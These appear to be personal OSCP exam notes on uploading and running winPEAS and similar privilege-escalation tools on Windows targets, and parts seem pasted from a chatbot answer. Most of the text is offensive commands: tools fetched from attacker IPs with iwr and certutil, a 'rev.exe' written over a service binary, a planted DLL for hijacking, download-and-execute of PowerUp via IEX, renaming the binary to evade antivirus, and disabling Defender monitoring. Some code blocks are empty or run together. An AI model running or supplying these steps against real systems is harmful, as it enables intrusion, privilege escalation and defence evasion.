```
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"
```
## You can also upload using winrm 
### **Running winPEAS on Windows Targets**
```
.\winpeas.exe | Out-File -Encoding ascii winpeas-ansi.txt
```
```

```
```
cat winpeas-ansi.txt | aha --black --title 'winPEAS Output' > winpeas-output.html
```
winPEAS is a powerful privilege escalation enumeration tool for Windows. Below are the **best methods** to run winPEAS, along with **troubleshooting steps** if it doesn’t work.

---
```
iwr -uri http://192.168.45.247:80/Scripts/winPEASany.exe -OutFile 'winpeas.exe'
```
```
iwr -uri http://10.10.14.6:80/Scripts/winPEASx64.exe -OutFile 'winpeas.exe'
```
```
iwr -uri http://192.168.45.184:8000/Challenge1/mscoree.dll -OutFile 'C:\DevelopmentExecutables\mscoree.dll'
```
```
iwr -uri http://192.168.45.162:80/Heist/rev.exe -OutFile 'C:\Program Files\nssm-2.24\win64\nssm.exe'
```
## **🔹 1. Uploading winPEAS to the Target Machine**

### **Option 1: Using PowerShell**


```
Invoke-WebRequest -Uri "http://192.168.45.247:80/Scripts/winPEASx64.exe" -OutFile "winPEAS.exe"
```

### **Option 2: Using SMB (If SMB Access is Available)**

On the attacker machine (Kali):

`impacket-smbserver share $(pwd) -smb2support`

On the target:

powershell

CopyEdit

`copy \\<your_ip>\share\winPEASx64.exe C:\Users\Public\winPEAS.exe`

### **Option 3: Using CertUtil (If Available)**


```
certutil -urlcache -f http://192.168.45.184:8000/
winPEAS.exe
```

---

## **🔹 2. Running winPEAS**

### **Standard Execution (Recommended)**

powershell

CopyEdit

`C:\Users\Public\winPEAS.exe`

or

powershell

CopyEdit

`.\winPEAS.exe`

### **Running in Quiet Mode (Faster Execution)**

powershell

CopyEdit

`.\winPEAS.exe quiet fast`

### **Redirect Output to a File**

powershell

CopyEdit

`winPEAS.exe > output.txt 2>&1 notepad output.txt`

---

## **🔹 3. winPEAS Not Working? Troubleshooting Steps**

If **winPEAS.exe** does not run or shows no output, check the following:

### **1️⃣ Check If .NET 4.5+ Is Installed**

winPEAS requires **.NET 4.5 or higher**.

powershell

CopyEdit

`reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\NET Framework Setup\NDP" reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full" /v Release`

- If you **only see .NET 2.0 or 3.x**, **winPEAS.exe will not work**.
- **Fix:** Use `winPEAS.bat` instead.

### **2️⃣ Try the Batch Script Version**

powershell

CopyEdit

`Invoke-WebRequest -Uri "https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEAS.bat" -OutFile "C:\Users\Public\winPEAS.bat" winPEAS.bat`

### **3️⃣ Rename winPEAS to Avoid AV Detection**

powershell

CopyEdit

`ren winPEAS.exe systemscan.exe .\systemscan.exe`

### **4️⃣ Run winPEAS with Debug Mode to See Errors**

powershell

CopyEdit

`.\winPEAS.exe debug`

### **5️⃣ Disable Windows Defender (If Possible)**

powershell

CopyEdit

`Set-MpPreference -DisableRealtimeMonitoring $true`

---

## **🔹 4. Alternative Enumeration Tools**

If winPEAS does not run, try:

### **Seatbelt (C#)**

powershell

CopyEdit

`Invoke-WebRequest -Uri "https://github.com/GhostPack/Seatbelt/releases/latest/download/Seatbelt.exe" -OutFile "C:\Users\Public\Seatbelt.exe" .\Seatbelt.exe all`

### **PowerUp (PowerShell)**

powershell

CopyEdit

`IEX (New-Object Net.WebClient).DownloadString("https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Privesc/PowerUp.ps1") Invoke-AllChecks`

### **Windows Exploit Suggester (For Kernel PrivEsc)**

bash

CopyEdit

`wget https://github.com/bitsadmin/wesng/releases/download/v3.0/wesng-3.0.tar.gz tar -xvzf wesng-3.0.tar.gz python3 wes.py systeminfo.txt`

---

## **🚀 TL;DR – OSCP Exam Quick Notes**

1. **Upload winPEAS** using `Invoke-WebRequest` or `certutil`.
2. **Run it** with:
    
    powershell
    
    CopyEdit
    
    `winPEAS.exe quiet fast`
    
3. **If no output:**
    - Check .NET version → Use `winPEAS.bat` if needed.
    - Rename `winPEAS.exe` to bypass AV.
    - Run `winPEAS.exe debug` for errors.